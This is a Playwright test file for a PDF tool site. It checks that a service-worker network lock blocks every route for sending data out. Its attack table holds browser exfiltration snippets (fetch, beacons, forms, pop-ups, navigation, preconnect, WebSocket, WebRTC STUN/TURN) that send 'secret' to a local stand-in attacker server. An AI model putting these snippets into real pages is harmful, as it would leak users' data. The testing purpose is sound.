// Proves the network lock (Chrome's Connection-Allowlist, sent by the service
// worker) closes the routes the Content-Security-Policy cannot: pop-ups, page
// navigation, link clicks, preconnect and WebRTC, plus everything the policy
// already covers. A local "outside" server and UDP/TCP listeners stand in for
// an attacker's machine and record anything that reaches them.
//
// The control test runs the same attacks with the service worker switched
// off (only the meta-tag policy left) and expects the uncovered routes to
// get through. That shows the attacks are real, so a pass above means the
// lock stopped them, not that the test missed them.
import http from 'node:http';
import net from 'node:net';
import dgram from 'node:dgram';
import path from 'node:path';
import { test as base, expect } from '@playwright/test';
import { startStaticServer } from '../static-server.mjs';
import { DIST, BASE, FIXTURES } from './guard.mjs';
import { RELAY_PAGES } from '../../security/policy.mjs';
import { collectLinkTargets, connectionAllowlist } from '../../security/link-targets.mjs';

const SITE_HOST = new URL(process.env.SITE_URL || 'https://rishabhjain08.github.io').host;
const LINKS = collectLinkTargets(DIST, SITE_HOST);

const listen = (server, ...args) =>
  new Promise((resolve) => server.listen(0, '127.0.0.1', ...args, () => resolve(server.address().port)));

const test = base.extend({
  server: [
    async ({}, use) => {
      const server = await startStaticServer({ root: DIST, base: BASE });
      await use(server);
      await server.close();
    },
    { scope: 'worker' },
  ],
  // The "attacker": an HTTP server on another origin (localhost, not
  // 127.0.0.1), a TCP listener and a UDP listener for WebRTC.
  outside: async ({}, use) => {
    const hits = [];
    const web = http.createServer((req, res) => {
      hits.push(`http ${req.method} ${req.url.slice(0, 40)}`);
      res.setHeader('Access-Control-Allow-Origin', '*');
      res.end('ok');
    });
    const tcp = net.createServer((socket) => {
      hits.push('tcp connection');
      socket.destroy();
    });
    const udp = dgram.createSocket('udp4');
    udp.on('message', () => hits.push('udp packet'));
    const webPort = await listen(web);
    const tcpPort = await listen(tcp);
    const udpPort = await new Promise((resolve) => udp.bind(0, '127.0.0.1', () => resolve(udp.address().port)));
    await use({ hits, web: `http://localhost:${webPort}`, tcpPort, udpPort });
    web.close();
    tcp.close();
    udp.close();
  },
});

// Each attack runs in a fresh load of the page. Pages that leave are fine:
// the result is judged only by what reached the outside listeners.
const ATTACKS = {
  fetch: ({ web }) => `fetch('${web}/fetch?secret', { method: 'POST', body: 'secret' }).catch(() => {})`,
  image: ({ web }) => `new Image().src = '${web}/image?secret'`,
  beacon: ({ web }) => `navigator.sendBeacon('${web}/beacon', 'secret')`,
  form: ({ web }) =>
    `const f = document.createElement('form'); f.method = 'post'; f.action = '${web}/form';
     document.body.append(f); f.submit()`,
  iframe: ({ web }) =>
    `const f = document.createElement('iframe'); f.src = '${web}/frame?secret'; document.body.append(f)`,
  'pop-up': ({ web }) => `window.open('${web}/popup?secret')`,
  'page navigation': ({ web }) => `setTimeout(() => { location.href = '${web}/navigate?secret'; }, 10)`,
  'link click': ({ web }) =>
    `const a = document.createElement('a'); a.href = '${web}/click?secret'; a.target = '_blank';
     document.body.append(a); a.click()`,
  preconnect: ({ tcpPort }) =>
    `const l = document.createElement('link'); l.rel = 'preconnect'; l.href = 'http://localhost:${tcpPort}';
     document.head.append(l)`,
  websocket: ({ web }) => `new WebSocket('${web.replace('http', 'ws')}/socket')`,
  'WebRTC (UDP and TCP)': ({ udpPort, tcpPort }) =>
    `(async () => {
       const pc = new RTCPeerConnection({ iceServers: [
         { urls: 'stun:127.0.0.1:${udpPort}' },
         { urls: 'turn:127.0.0.1:${tcpPort}?transport=tcp', username: 'secret', credential: 'x' } ] });
       pc.createDataChannel('x');
       await pc.setLocalDescription(await pc.createOffer());
     })().catch(() => {})`,
  'WebRTC from a new frame': ({ udpPort }) =>
    `(async () => {
       const f = document.createElement('iframe'); document.body.append(f);
       const pc = new f.contentWindow.RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${udpPort}' }] });
       pc.createDataChannel('x');
       await pc.setLocalDescription(await pc.createOffer());
     })().catch(() => {})`,
  'worker from a blob': ({ web }) =>
    `new Worker(URL.createObjectURL(new Blob(["fetch('${web}/blob-worker').catch(() => {})"],
       { type: 'text/javascript' })))`,
  'worker from this site': () => `new Worker('__lock-test-worker.js')`,
};

/** Routes the meta-tag policy alone does not cover: they must leak without the service worker. */
const UNCOVERED_BY_CSP = [
  'pop-up',
  'page navigation',
  'link click',
  'WebRTC (UDP and TCP)',
  'WebRTC from a new frame',
];

/**
 * Runs one attack in a fresh page and returns what reached the outside
 * listeners. A tab that crashes (some Chrome versions crash a page whose
 * WebRTC connection the lock refuses) sends nothing more, so it is recorded
 * in `crashes` and judged, like every attack, by what arrived.
 */
async function attack(context, server, outside, route, name, crashes = []) {
  const page = await context.newPage();
  page.on('crash', () => crashes.push(name));
  outside.hits.length = 0;
  await page.goto(`${server.url}${route}`, { waitUntil: 'load' });
  try {
    await page.evaluate(ATTACKS[name](outside));
  } catch {
    // The page may be navigating away or have crashed; what counts is what got out.
  }
  await new Promise((resolve) => setTimeout(resolve, 2500));
  const hits = [...new Set(outside.hits)];
  for (const p of context.pages()) await p.close().catch(() => {});
  return hits;
}

async function serveTestWorker(context, server, outside) {
  // A worker script of this site that tries to send data out. It is served
  // through the service worker like any real worker of the site.
  await context.route(`${server.url}__lock-test-worker.js`, (route) =>
    route.fulfill({
      contentType: 'text/javascript',
      body: `fetch('${outside.web}/site-worker?secret').catch(() => {});`,
    })
  );
}

for (const route of ['merge-pdf', ...RELAY_PAGES.slice(0, 1)]) {
  test(`with the network lock, nothing leaves ${route} by any route`, async ({ browser, server, outside }) => {
    const context = await browser.newContext();
    await serveTestWorker(context, server, outside);
    const first = await context.newPage();
    await first.goto(`${server.url}${route}`, { waitUntil: 'load' });
    await first.waitForFunction(
      () => document.documentElement.getAttribute('data-file-tools-protection') === 'locked',
      null,
      { timeout: 20_000 }
    );
    // The page really carries the lock, and it names only this site, the
    // exact outside links the pages show, and the relay on timestamping pages.
    const response = await first.goto(`${server.url}${route}`, { waitUntil: 'load' });
    const lock = (await response.allHeaders())['connection-allowlist'];
    // The relay is off by default, so even a timestamping page lists no relay.
    expect(lock).toBe(connectionAllowlist('', LINKS));
    await first.close();

    const leaks = {};
    const crashes = [];
    for (const name of Object.keys(ATTACKS)) {
      const hits = await attack(context, server, outside, route, name, crashes);
      if (hits.length) leaks[name] = hits;
    }
    if (crashes.length) {
      test.info().annotations.push({ type: 'tab crashed (nothing sent)', description: crashes.join(', ') });
      console.log(`[network-lock] ${route}: tab crashed during: ${crashes.join(', ')}`);
    }
    expect(leaks).toEqual({});
    await context.close();
  });
}

test('control: without the service worker, the routes the meta-tag policy cannot cover do leak', async ({ browser, server, outside }) => {
  const context = await browser.newContext({ serviceWorkers: 'block' });
  await serveTestWorker(context, server, outside);
  const leaked = [];
  for (const name of UNCOVERED_BY_CSP) {
    if ((await attack(context, server, outside, 'merge-pdf', name)).length) leaked.push(name);
  }
  expect(leaked).toEqual(UNCOVERED_BY_CSP);
  await context.close();
});

test('no tool takes a file before the lock is confirmed', async ({ browser, server }) => {
  const context = await browser.newContext();
  // Simulate a first visit where the service worker has not taken over yet.
  await context.addInitScript(() => {
    navigator.serviceWorker.register = () => new Promise(() => {});
  });
  const page = await context.newPage();
  await page.goto(`${server.url}merge-pdf`, { waitUntil: 'load' });
  await page.setInputFiles('#file-input', path.join(FIXTURES, 'doc-a.pdf'));
  await expect(page.locator('#ft-protection-wait')).toBeVisible();
  expect(await page.evaluate(() => document.querySelector('#file-input').files.length)).toBe(0);
  expect(await page.evaluate(() => document.documentElement.getAttribute('data-file-tools-protection'))).toBeNull();
  await context.close();
});

test('without a service worker the page says protection is reduced', async ({ browser, server }) => {
  const context = await browser.newContext({ serviceWorkers: 'block' });
  const page = await context.newPage();
  await page.goto(`${server.url}merge-pdf`, { waitUntil: 'load' });
  await expect(page.locator('html')).toHaveAttribute('data-file-tools-protection', 'reduced');
  const note = page.locator('#ft-protection-note');
  await expect(note).toBeVisible();
  await expect(note).toContainText('only the basic protection is on');
  await expect(note.locator('a')).toHaveAttribute('href', `${BASE}privacy-and-source#network-lock`);
  await context.close();
});

test('a browser without the network lock is told so', async ({ browser, server }) => {
  const context = await browser.newContext();
  await context.addInitScript(() => {
    Object.defineProperty(navigator, 'userAgentData', { value: { brands: [{ brand: 'Chromium', version: '151' }] } });
  });
  const page = await context.newPage();
  await page.goto(`${server.url}merge-pdf`, { waitUntil: 'load' });
  await expect(page.locator('html')).toHaveAttribute('data-file-tools-protection', 'locked', { timeout: 20_000 });
  const note = page.locator('#ft-protection-note');
  await expect(note).toContainText('does not support the network lock');
  await note.getByRole('button', { name: 'Close' }).click();
  await expect(note).toBeHidden();
  // Closed notes stay closed on later pages.
  await page.goto(`${server.url}compress-pdf`, { waitUntil: 'load' });
  await expect(page.locator('html')).toHaveAttribute('data-file-tools-protection', 'locked');
  await expect(page.locator('#ft-protection-note')).toHaveCount(0);
  await context.close();
});

test('this browser (Chromium 152+) shows no note', async ({ browser, server }) => {
  const context = await browser.newContext();
  const page = await context.newPage();
  await page.goto(`${server.url}merge-pdf`, { waitUntil: 'load' });
  await expect(page.locator('html')).toHaveAttribute('data-file-tools-protection', 'locked', { timeout: 20_000 });
  await page.waitForTimeout(500);
  await expect(page.locator('#ft-protection-note')).toHaveCount(0);
  await context.close();
});

test('outside links: the ones the pages show open, nothing else does', async ({ browser, server }) => {
  expect(LINKS.length, 'the source code link at least').toBeGreaterThan(0);
  const context = await browser.newContext();
  const reached = [];
  // Stand-in for the outside sites, so nothing leaves the machine.
  await context.route(
    (u) => u.protocol.startsWith('http') && u.origin !== server.origin,
    (r) => {
      reached.push(r.request().url());
      return r.fulfill({ contentType: 'text/html', body: 'outside site' });
    }
  );
  const page = await context.newPage();
  await page.goto(`${server.url}privacy-and-source`, { waitUntil: 'load' });
  await expect(page.locator('html')).toHaveAttribute('data-file-tools-protection', 'locked', { timeout: 20_000 });

  // A link the page shows (the AGPL source code link) opens.
  const source = LINKS.find((l) => l.endsWith('/file-tools'));
  await page.locator(`a[href="${source}"]`).first().click();
  await page.waitForURL(source);
  expect(reached).toEqual([source]);

  // The same address with data added, or any other outside link, does not:
  // the guard explains instead of letting the browser show an error page.
  await page.goto(`${server.url}privacy-and-source`, { waitUntil: 'load' });
  await expect(page.locator('html')).toHaveAttribute('data-file-tools-protection', 'locked', { timeout: 20_000 });
  for (const href of [`${source}?d=secret`, 'https://example.org/collect?d=secret']) {
    await page.evaluate((h) => {
      const a = Object.assign(document.createElement('a'), { href: h, id: 'probe', textContent: 'probe' });
      document.body.prepend(a);
    }, href);
    await page.locator('#probe').click();
    await expect(page.locator('#ft-link-blocked')).toContainText(href);
    await page.evaluate(() => document.getElementById('probe').remove());
  }
  expect(page.url()).toBe(`${server.url}privacy-and-source`);
  expect(reached).toEqual([source]);
  await context.close();
});

test('the relay appears in the lock only on timestamping pages, and only while switched on', async ({ browser, server }) => {
  const context = await browser.newContext();
  const page = await context.newPage();
  const lockOf = async (route) => {
    const response = await page.goto(`${server.url}${route}`, { waitUntil: 'load' });
    await expect(page.locator('html')).toHaveAttribute('data-file-tools-protection', 'locked', { timeout: 20_000 });
    return (await response.allHeaders())['connection-allowlist'];
  };
  await lockOf('merge-pdf');
  const set = (allow) =>
    page.evaluate(
      (allow) =>
        new Promise((resolve) => {
          const channel = new MessageChannel();
          channel.port1.onmessage = (e) => resolve(e.data.relay);
          navigator.serviceWorker.controller.postMessage({ type: 'file-tools-relay', allow }, [channel.port2]);
        }),
      allow
    );
  expect(await lockOf(RELAY_PAGES[0])).toBe(connectionAllowlist('', LINKS));
  expect(await set(true)).toBe(true);
  expect(await lockOf(RELAY_PAGES[0])).toBe(connectionAllowlist(RELAY_PAGES[0], LINKS));
  expect(await lockOf('merge-pdf')).toBe(connectionAllowlist('', LINKS));
  expect(await set(false)).toBe(false);
  expect(await lockOf(RELAY_PAGES[0])).toBe(connectionAllowlist('', LINKS));
  await context.close();
});
